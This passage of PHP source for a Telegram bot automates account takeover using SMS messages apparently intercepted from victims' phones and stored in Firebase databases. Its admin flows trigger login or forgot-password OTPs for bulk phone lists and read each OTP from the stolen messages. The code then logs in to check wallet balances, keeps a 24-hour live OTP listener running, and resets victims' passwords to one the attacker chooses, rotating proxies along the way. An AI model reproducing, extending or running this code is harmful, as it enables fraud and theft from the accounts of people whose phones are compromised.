        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'mobile' => (string)$phone,
            'countrycode' => '91',
            'otp' => (string)$otp,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
        CURLOPT_COOKIEJAR => $cookieJar,
        CURLOPT_COOKIEFILE => $cookieJar,
        CURLOPT_HEADERFUNCTION => function($curl, $headerLine) use (&$respHeaders) {
            $len = strlen($headerLine);
            $parts = explode(':', $headerLine, 2);
            if (count($parts) === 2) {
                $respHeaders[strtolower(trim($parts[0]))] = trim($parts[1]);
            }
            return $len;
        },
        CURLOPT_TIMEOUT => 12,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err = curl_error($ch);
    curl_close($ch);

    if ($err !== '') {
        @unlink($cookieJar);
        return ['ok' => false, 'token' => null, 'json' => null, 'cookieJar' => null, 'issue' => 'LOGIN NET ERROR'];
    }

    $json = ($raw !== false && $raw !== '') ? json_decode((string)$raw, true) : null;
    if ($code < 200 || $code >= 300 || (is_array($json) && isset($json['success']) && $json['success'] === false)) {
        $msg = is_array($json) ? trim((string)($json['message'] ?? $json['msg'] ?? $json['error'] ?? '')) : '';
        @unlink($cookieJar);
        return ['ok' => false, 'token' => null, 'json' => $json, 'cookieJar' => null, 'issue' => $msg !== '' ? ('LOGIN FAIL - ' . substr($msg, 0, 24)) : ('LOGIN FAIL ' . $code)];
    }

    $token = is_array($json) ? findTokenRecursive($json) : null;
    if (!$token) {
        foreach (['authorization', 'x-access-token', 'x-auth-token', 'token'] as $hk) {
            if (!empty($respHeaders[$hk])) {
                $token = preg_replace('/^Bearer\s+/i', '', $respHeaders[$hk]);
                break;
            }
        }
    }
    if (!$token && file_exists($cookieJar)) {
        $cookieTxt = (string)file_get_contents($cookieJar);
        if (preg_match('/(eyJ[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+)/', $cookieTxt, $m)) {
            $token = $m[1];
        }
    }

    return [
        'ok' => true,
        'token' => $token,
        'json' => is_array($json) ? $json : [],
        'cookieJar' => $cookieJar,
        'issue' => '',
    ];
}

function checkSingleAccountBalanceWithOtp($phone, $otp, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $sess = loginWithOtpSession($phone, $otp, $proxy, $cfg['key']);
    if (empty($sess['ok'])) {
        return ['ok' => false, 'balance' => 'N/A', 'issue' => $sess['issue'] ?: 'LOGIN FAIL'];
    }

    $cookieJar = $sess['cookieJar'];
    $token = $sess['token'];
    $balFound = is_array($sess['json']) ? findBalanceRecursive($sess['json']) : null;

    if ($balFound === null) {
        $chInfo = curl_init($cfg['user_info']);
        curl_setopt_array($chInfo, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode([]),
            CURLOPT_HTTPHEADER => browserHeaders(true, $token, $cfg['key']),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chInfo, $proxy);
        $rawInfo = curl_exec($chInfo);
        $codeInfo = (int)curl_getinfo($chInfo, CURLINFO_HTTP_CODE);
        curl_close($chInfo);
        $jsonInfo = ($rawInfo !== false && $rawInfo !== '') ? json_decode((string)$rawInfo, true) : null;
        if (is_array($jsonInfo)) {
            $balFound = findBalanceRecursive($jsonInfo);
        }

        if ($balFound === null && $codeInfo >= 200 && $codeInfo < 300 && trim((string)$rawInfo) === '') {
            $chCfg = curl_init($cfg['client_config']);
            curl_setopt_array($chCfg, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_HTTPGET => true,
                CURLOPT_HTTPHEADER => browserHeaders(true, $token, $cfg['key']),
                CURLOPT_COOKIEJAR => $cookieJar,
                CURLOPT_COOKIEFILE => $cookieJar,
                CURLOPT_TIMEOUT => 12,
                CURLOPT_CONNECTTIMEOUT => 6,
                CURLOPT_ENCODING => '',
                CURLOPT_SSL_VERIFYPEER => false,
            ]);
            applyProxyToCurl($chCfg, $proxy);
            $rawCfg = curl_exec($chCfg);
            curl_close($chCfg);
            $jsonCfg = ($rawCfg !== false && $rawCfg !== '') ? json_decode((string)$rawCfg, true) : null;
            if (is_array($jsonCfg)) {
                $balFound = findBalanceRecursive($jsonCfg);
            }
        }
    }

    if ($cookieJar) @unlink($cookieJar);

    if ($balFound !== null) {
        $bVal = isset($balFound['raw']) ? (string)$balFound['raw'] : (string)array_values($balFound)[0];
        return ['ok' => true, 'balance' => $bVal, 'issue' => ''];
    }

    return ['ok' => false, 'balance' => 'N/A', 'issue' => 'BALANCE NAHI MILA'];
}

/* ================= ADMIN FIRE BALANCE FLOW ================= */

function handleAdminFireBalanceStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, ['step' => 'awaiting_firebal_phones']);
    send_premium($chat_id, [
        ['🔥', null], [" FIRE BALANCE (OTP LOGIN)\n\n", null],
        ["BULK PHONE NUMBERS BHEJEIN JINKA BALANCE CHECK KARNA HAI (TEXT ME YA .TXT FILE ME):", null],
    ], cancelKeyboard());
}

function handleAdminFireBalancePhonesInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT PHONE NUMBERS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_firebal_fb',
        'firebal_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " NUMBERS\n\n", null],
        ['🔗', null], [" AB FIREBASE URL PASTE KAREIN YA .TXT FILE BHEJEIN:", null],
    ], cancelKeyboard());
}

function runAdminFireBalanceFlow($uid, $chat_id, $targetPhones, $urls, $scan_msg_id = null, $site = null) {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    clearUserManualPage($uid);

    $targetMap = [];
    foreach ($targetPhones as $ph) {
        $clean = cleanPhone($ph);
        if ($clean) $targetMap[$clean] = true;
    }

    $start_time = time();
    $matchedDevices = [];
    $foundPhones = [];
    $failed_urls = 0;
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $st = getTerminalState($uid);
        if (!empty($st['cancelled'])) break;

        $batchRes = fastBatchScanFirebases($batchUrls, 3, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $ph = $d['phone'] ?? '';
                    if ($ph === '' || !isset($targetMap[$ph]) || isset($foundPhones[$ph])) continue;
                    $foundPhones[$ph] = true;
                    $d['base_url'] = $url;
                    $matchedDevices[$url . ':::' . $cid] = $d;
                }
            } else {
                $failed_urls++;
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsedScan = max(0, time() - $start_time);
            $lastUrl = end($batchUrls);
            $host = parse_url((string)$lastUrl, PHP_URL_HOST) ?: (string)$lastUrl;
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" SEARCHING TARGET NUMBERS IN FIREBASE...\n\n", null],
                ["📌 URL: {$scannedCount}/{$totalUrls} | ⏱ {$elapsedScan}s\n\n", null],
                ["🔗 BATCH: <code>" . substr($host, 0, 28) . "</code>\n", null],
                ["🎯 MATCHED: " . count($foundPhones) . "/" . count($targetMap) . " | 🟢 FB: " . count($working_urls), null]
            ]);
        }
    }

    if ($scan_msg_id) {
        @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    $list = [];
    $devIdx = 0;
    $usedProxies = [];
    foreach ($targetPhones as $ph) {
        $clean = cleanPhone($ph);
        if (!$clean) continue;
        $matchedDev = null;
        foreach ($matchedDevices as $cid => $d) {
            if (($d['phone'] ?? '') === $clean) {
                $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
                $matchedDev = ['cid' => $cleanCid, 'base_url' => $d['base_url']];
                break;
            }
        }
        if ($matchedDev) {
            $list[] = [
                'cid' => $matchedDev['cid'],
                'phone' => $clean,
                'base_url' => $matchedDev['base_url'],
                'proxy' => pickUnusedProxy($usedProxies, $devIdx),
                'status' => 'pending',
                'error' => '',
                'otp' => '',
                'balance' => '',
                'baseline' => [],
            ];
            $devIdx++;
        } else {
            $list[] = [
                'cid' => '',
                'phone' => $clean,
                'base_url' => '',
                'proxy' => null,
                'status' => 'failed',
                'error' => 'FIREBASE ME NUMBER NAHI MILA',
                'otp' => '',
                'balance' => '',
                'baseline' => [],
            ];
        }
    }

    $total = count($list);
    $done = 0;
    $success = 0;
    $failed = 0;
    foreach ($list as $item) {
        if ($item['status'] === 'failed') {
            $done++;
            $failed++;
        }
    }

    $totalPages = count(computePages($total));
    $term = [
        'chat_id' => $chat_id,
        'uid' => $uid,
        'site' => $siteKey,
        'url' => implode(',', array_slice($working_urls, 0, 50)),
        'total' => $total,
        'current_page' => 0,
        'done' => $done,
        'success' => $success,
        'failed' => $failed,
        'devices' => $list,
        'msg_id' => null,
        'cancelled' => false,
        'completed' => false,
        'started_at' => time(),
    ];
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] !== 'pending' || empty($dev['base_url']) || empty($dev['cid'])) continue;
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    if (!empty($baselineUrls)) {
        $baselineRaw = multiGetJson($baselineUrls, 5);
        foreach ($baselineRaw as $i => $msgs) {
            if (is_array($msgs)) $term['devices'][$i]['baseline'] = array_map('strval', array_keys($msgs));
        }
        setTerminalState($uid, $term);
    }

    $pending_otp = [];
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'pending') {
            $term['devices'][$i]['status'] = 'sending_otp';
            $pending_otp[$i] = 1;
        }
    }
    setTerminalState($uid, $term);
    renderTerminal($uid, false, true);

    for ($try = 1; $try <= 5; $try++) {
        if (empty($pending_otp)) break;
        $still_pending = [];
        foreach (array_chunk($pending_otp, BATCH_SIZE, true) as $chunk) {
            $mh = curl_multi_init(); $hs = [];
            foreach ($chunk as $i => $attempt) {
                $hs[$i] = buildSendOtpHandle($term['devices'][$i]['phone'], $term['devices'][$i]['proxy'] ?? null, 'login-otp', $siteKey);
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
            do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                $cErr = curl_error($ch);
                curl_multi_remove_handle($mh, $ch); curl_close($ch);
                $j = json_decode((string)$r, true);
                $attempt = $chunk[$i];

                $otpSentOk = ($code >= 200 && $code < 300) && (
                    !empty($j['success'])
                    || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1', 'sent']))
                    || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'otp') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                );

                if ($otpSentOk) {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                } else {
                    if ($cErr !== '' || $code === 0 || $code === 407) {
                        $term['devices'][$i]['proxy'] = pickUnusedProxy($usedProxies, $i + $try);
                    }
                    if ($try < 5) $still_pending[$i] = $attempt + 1;
                    else {
                        $term['devices'][$i]['status'] = 'failed';
                        $apiErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $cErr !== '' ? 'OTP NET ERR' : ($apiErr !== '' ? substr($apiErr, 0, 24) : ('OTP FAIL ' . $code));
                        $term['failed']++; $term['done']++;
                    }
                }
            }
            curl_multi_close($mh);
        }
        $pending_otp = $still_pending;
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }

    $waitStart = time();
    while ((time() - $waitStart) < OTP_WAIT_SECONDS) {
        $term = getTerminalState($uid);
        if (!empty($term['cancelled'])) break;

        $check_devices = [];
        foreach ($term['devices'] as $i => $dev) {
            if ($dev['status'] === 'waiting_otp') {
                $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
                $check_devices[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }

        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (!is_array($msgs)) continue;
                foreach ($msgs as $mid => $msg) {
                    if (!is_array($msg)) continue;
                    $body = extractMessageText($msg);
                    if ($body === '') continue;
                    if (in_array((string)$mid, $term['devices'][$i]['baseline'])) continue;
                    $otp = extractOtp($body);
                    if (!$otp) continue;

                    $term['devices'][$i]['baseline'][] = (string)$mid;
                    $term['devices'][$i]['otp'] = $otp;

                    $balRes = checkSingleAccountBalanceWithOtp(
                        $term['devices'][$i]['phone'],
                        $otp,
                        $term['devices'][$i]['proxy'] ?? null,
                        $siteKey
                    );
                    if (!empty($balRes['ok'])) {
                        $term['devices'][$i]['status'] = 'completed';
                        $term['devices'][$i]['balance'] = '₹' . $balRes['balance'];
                        $term['success']++;
                    } else {
                        $term['devices'][$i]['status'] = 'failed';
                        $term['devices'][$i]['error'] = $balRes['issue'] ?: 'BALANCE FAIL';
                        $term['failed']++;
                    }
                    $term['done']++;
                    break;
                }
            }
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }

        $all_done = true;
        foreach ($term['devices'] as $dev) {
            if ($dev['status'] === 'waiting_otp') { $all_done = false; break; }
        }
        if ($all_done) break;

        renderTerminal($uid, false, true);
        usleep(500000);
    }

    $term = getTerminalState($uid);
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'waiting_otp') {
            $term['devices'][$i]['status'] = 'failed';
            $term['devices'][$i]['error'] = 'OTP TIMEOUT (' . OTP_WAIT_SECONDS . 'S)';
            $term['failed']++; $term['done']++;
        }
    }

    $term['completed'] = true;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $chunks = array_chunk($term['devices'], PAGE_SIZE);
    $totalChunks = count($chunks);
    foreach ($chunks as $cIdx => $chunkRows) {
        $parts = [
            ['🔥', null], [" FIRE BALANCE RESULT (" . ($cIdx + 1) . "/{$totalChunks})\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📊', null], [" TOTAL: $total | ", null],
            ['✅', null], [" OK: " . ($term['success'] ?? 0) . " | ", null],
            ['❌', null], [" FAILED: " . ($term['failed'] ?? 0) . "\n\n", null],
        ];
        foreach ($chunkRows as $r) {
            $parts[] = ['⭐', null];
            $parts[] = [" " . $r['phone'] . " ", null];
            if ($r['status'] === 'completed' && !empty($r['balance'])) {
                $parts[] = ['✅', null];
                $parts[] = [" " . $r['balance'] . "\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" " . ($r['error'] ?? 'FAILED') . "\n", null];
            }
        }
        send_premium($chat_id, $parts, ($cIdx === $totalChunks - 1) ? mainMenuKeyboard($uid) : null);
    }
}

/* ================= ADMIN SEND OTP FLOW ================= */

function handleAdminSendOtpStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, ['step' => 'awaiting_sendotp_phones']);
    send_premium($chat_id, [
        ['📨', null], [" LIVE OTP LISTENER\n\n", null],
        ["BULK NUMBERS BHEJEIN JINKE OTP LIVE DEKHNE HAIN (TEXT ME YA .TXT FILE ME):", null],
    ], cancelKeyboard());
}

function handleAdminSendOtpPhonesInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT PHONE NUMBERS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_sendotp_fb',
        'sendotp_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " NUMBERS\n\n", null],
        ['🔗', null], [" AB FIREBASE URL PASTE KAREIN YA .TXT FILE BHEJEIN:", null],
    ], cancelKeyboard());
}

function runAdminSendOtpFlow($uid, $chat_id, $targetPhones, $urls, $scan_msg_id = null) {
    if (!isAdmin($uid)) return;
    clearUserManualPage($uid);

    $targetMap = [];
    foreach ($targetPhones as $ph) {
        $clean = cleanPhone($ph);
        if ($clean) $targetMap[$clean] = true;
    }

    $start_time = time();
    $matchedDevices = [];
    $foundPhones = [];
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $st = getTerminalState($uid);
        if (!empty($st['cancelled'])) break;

        $batchRes = fastBatchScanFirebases($batchUrls, 3, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $ph = $d['phone'] ?? '';
                    if ($ph === '' || !isset($targetMap[$ph]) || isset($foundPhones[$ph])) continue;
                    $foundPhones[$ph] = true;
                    $d['base_url'] = $url;
                    $matchedDevices[$url . ':::' . $cid] = $d;
                }
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsedScan = max(0, time() - $start_time);
            $lastUrl = end($batchUrls);
            $host = parse_url((string)$lastUrl, PHP_URL_HOST) ?: (string)$lastUrl;
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" SEARCHING TARGET NUMBERS IN FIREBASE...\n\n", null],
                ["📌 URL: {$scannedCount}/{$totalUrls} | ⏱ {$elapsedScan}s\n\n", null],
                ["🔗 BATCH: <code>" . substr($host, 0, 28) . "</code>\n", null],
                ["🎯 MATCHED: " . count($foundPhones) . "/" . count($targetMap) . " | 🟢 FB: " . count($working_urls), null]
            ]);
        }
    }

    if ($scan_msg_id) {
        @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    $list = [];
    foreach ($targetPhones as $ph) {
        $clean = cleanPhone($ph);
        if (!$clean) continue;
        $matchedDev = null;
        foreach ($matchedDevices as $cid => $d) {
            if (($d['phone'] ?? '') === $clean) {
                $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
                $matchedDev = ['cid' => $cleanCid, 'base_url' => $d['base_url']];
                break;
            }
        }
        if ($matchedDev) {
            $list[] = [
                'cid' => $matchedDev['cid'],
                'phone' => $clean,
                'base_url' => $matchedDev['base_url'],
                'status' => 'waiting_otp',
                'error' => '',
                'otp' => '',
                'otps' => [],
                'baseline' => [],
            ];
        } else {
            $list[] = [
                'cid' => '',
                'phone' => $clean,
                'base_url' => '',
                'status' => 'failed',
                'error' => 'FIREBASE ME NUMBER NAHI MILA',
                'otp' => '',
                'otps' => [],
                'baseline' => [],
            ];
        }
    }

    $total = count($list);
    $done = 0;
    $success = 0;
    $failed = 0;
    foreach ($list as $item) {
        if ($item['status'] === 'failed') {
            $done++;
            $failed++;
        }
    }

    $totalPages = count(computePages($total));
    $term = [
        'chat_id' => $chat_id,
        'uid' => $uid,
        'mode' => 'live_otp_listener',
        'url' => implode(',', array_slice($working_urls, 0, 50)),
        'total' => $total,
        'current_page' => 0,
        'done' => $done,
        'success' => $success,
        'failed' => $failed,
        'devices' => $list,
        'msg_id' => null,
        'cancelled' => false,
        'completed' => false,
        'started_at' => time(),
    ];
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] !== 'waiting_otp' || empty($dev['base_url']) || empty($dev['cid'])) continue;
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    if (!empty($baselineUrls)) {
        $baselineRaw = multiGetJson($baselineUrls, 5);
        foreach ($baselineRaw as $i => $msgs) {
            if (is_array($msgs)) $term['devices'][$i]['baseline'] = array_map('strval', array_keys($msgs));
        }
        setTerminalState($uid, $term);
    }

    renderTerminal($uid, false, true);

    $maxListenerSeconds = 86400;
    $listenStart = time();
    while ((time() - $listenStart) < $maxListenerSeconds) {
        $term = getTerminalState($uid);
        if (!$term || !empty($term['cancelled']) || !empty($term['completed'])) break;

        $check_devices = [];
        foreach ($term['devices'] as $i => $dev) {
            if (!empty($dev['base_url']) && !empty($dev['cid'])) {
                $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
                $check_devices[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }

        $anyNewOtp = false;
        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (!is_array($msgs)) continue;
                ksort($msgs);
                foreach ($msgs as $mid => $msg) {
                    $midStr = (string)$mid;
                    if (in_array($midStr, $term['devices'][$i]['baseline'], true)) continue;
                    $term['devices'][$i]['baseline'][] = $midStr;
                    if (!is_array($msg)) continue;
                    $body = extractMessageText($msg);
                    if ($body === '') continue;
                    $otp = extractOtp($body);
                    if ($otp) {
                        $anyNewOtp = true;
                        $term['devices'][$i]['otp'] = $otp;
                        if (!is_array($term['devices'][$i]['otps'])) $term['devices'][$i]['otps'] = [];
                        $term['devices'][$i]['otps'][] = $otp;
                        if ($term['devices'][$i]['status'] !== 'completed') {
                            $term['devices'][$i]['status'] = 'completed';
                            $term['success']++;
                            $term['done']++;
                        }
                    }
                }
            }
        }

        if ($anyNewOtp) {
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        } else {
            renderTerminal($uid, false, false);
        }

        usleep(700000);
    }

    $term = getTerminalState($uid);
    if ($term) {
        $term['completed'] = true;
        setTerminalState($uid, $term);
        renderTerminal($uid, true, true);
    }
}

/* ================= ADMIN FORGET PASSWORD FLOW ================= */

function buildForgotOtpHandle($phone, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $ch = curl_init($cfg['send_otp']);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'type' => 'forgot-password',
            'mobile' => (string)$phone,
            'countrycode' => '91',
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
        CURLOPT_TIMEOUT => 12,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildResetForgotPasswordHandle($phone, $otp, $newPassword, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $ch = curl_init($cfg['reset_forgot_password']);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'mobile' => (string)$phone,
            'countrycode' => '91',
            'password' => (string)$newPassword,
            'confirm_password' => (string)$newPassword,
            'otp' => (int)$otp,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
        CURLOPT_TIMEOUT => 12,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function handleAdminForgetStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, ['step' => 'awaiting_forget_newpass']);
    send_premium($chat_id, [
        ['🔓', null], [" ADMIN FORGET PASSWORD\n\n", null],
        ["JO NAYA PASSWORD SET KARNA HAI WO BHEJEIN (EXAMPLE: ", null], ['Imran@8090', null, 'code'], ["):", null],
    ], cancelKeyboard());
}

function handleAdminForgetNewPassInput($uid, $chat_id, $text) {
    if (!isAdmin($uid)) return;
    $newPass = trim((string)$text);
    if ($newPass === '') {
        send_premium($chat_id, [['❌', null], [' PASSWORD KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_forget_phones',
        'forget_new_pass' => $newPass,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" NEW PASSWORD SET: ", null], [$newPass, null, 'code'],
        ["\n\n📱 ", null], ["JIN NUMBERS KA PASSWORD FORGET KARNA HAI UNKI BULK LIST BHEJEIN (TEXT YA .TXT FILE):", null],
    ], cancelKeyboard());
}

function handleAdminForgetPhonesInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT PHONE NUMBERS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid);
    setState($uid, [
        'step' => 'awaiting_forget_fb',
        'forget_new_pass' => $st['forget_new_pass'] ?? '',
        'forget_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " NUMBERS\n\n", null],
        ['🔗', null], [" AB FIREBASE URL PASTE KAREIN YA .TXT FILE BHEJEIN:", null],
    ], cancelKeyboard());
}

function runAdminForgetPasswordFlow($uid, $chat_id, $targetPhones, $newPassword, $urls, $scan_msg_id = null, $site = null) {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    clearUserManualPage($uid);

    $customPass = trim((string)$newPassword);
    if ($customPass === '') {
        $savedPasses = getUserPasswords($uid);
        $customPass = $savedPasses['account_password'] !== '' ? $savedPasses['account_password'] : 'Imran@8090';
    }

    $targetMap = [];
    foreach ($targetPhones as $ph) {
        $clean = cleanPhone($ph);
        if ($clean) $targetMap[$clean] = true;
    }

    $start_time = time();
    $matchedDevices = [];
    $foundPhones = [];
    $failed_urls = 0;
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $st = getTerminalState($uid);
        if (!empty($st['cancelled'])) break;

        $batchRes = fastBatchScanFirebases($batchUrls, 3, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $ph = $d['phone'] ?? '';
                    if ($ph === '' || !isset($targetMap[$ph]) || isset($foundPhones[$ph])) continue;
                    $foundPhones[$ph] = true;
                    $d['base_url'] = $url;
                    $matchedDevices[$url . ':::' . $cid] = $d;
                }
            } else {
                $failed_urls++;
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsedScan = max(0, time() - $start_time);
            $lastUrl = end($batchUrls);
            $host = parse_url((string)$lastUrl, PHP_URL_HOST) ?: (string)$lastUrl;
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" SEARCHING TARGET NUMBERS IN FIREBASE...\n\n", null],
                ["📌 URL: {$scannedCount}/{$totalUrls} | ⏱ {$elapsedScan}s\n\n", null],
                ["🔗 BATCH: <code>" . substr($host, 0, 28) . "</code>\n", null],
                ["🎯 MATCHED: " . count($foundPhones) . "/" . count($targetMap) . " | 🟢 FB: " . count($working_urls), null]
            ]);
        }
    }

    if ($scan_msg_id) {
        @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    $list = [];
    $devIdx = 0;
    $usedProxies = [];
    foreach ($targetPhones as $ph) {
        $clean = cleanPhone($ph);
        if (!$clean) continue;
        $matchedDev = null;
        foreach ($matchedDevices as $cid => $d) {
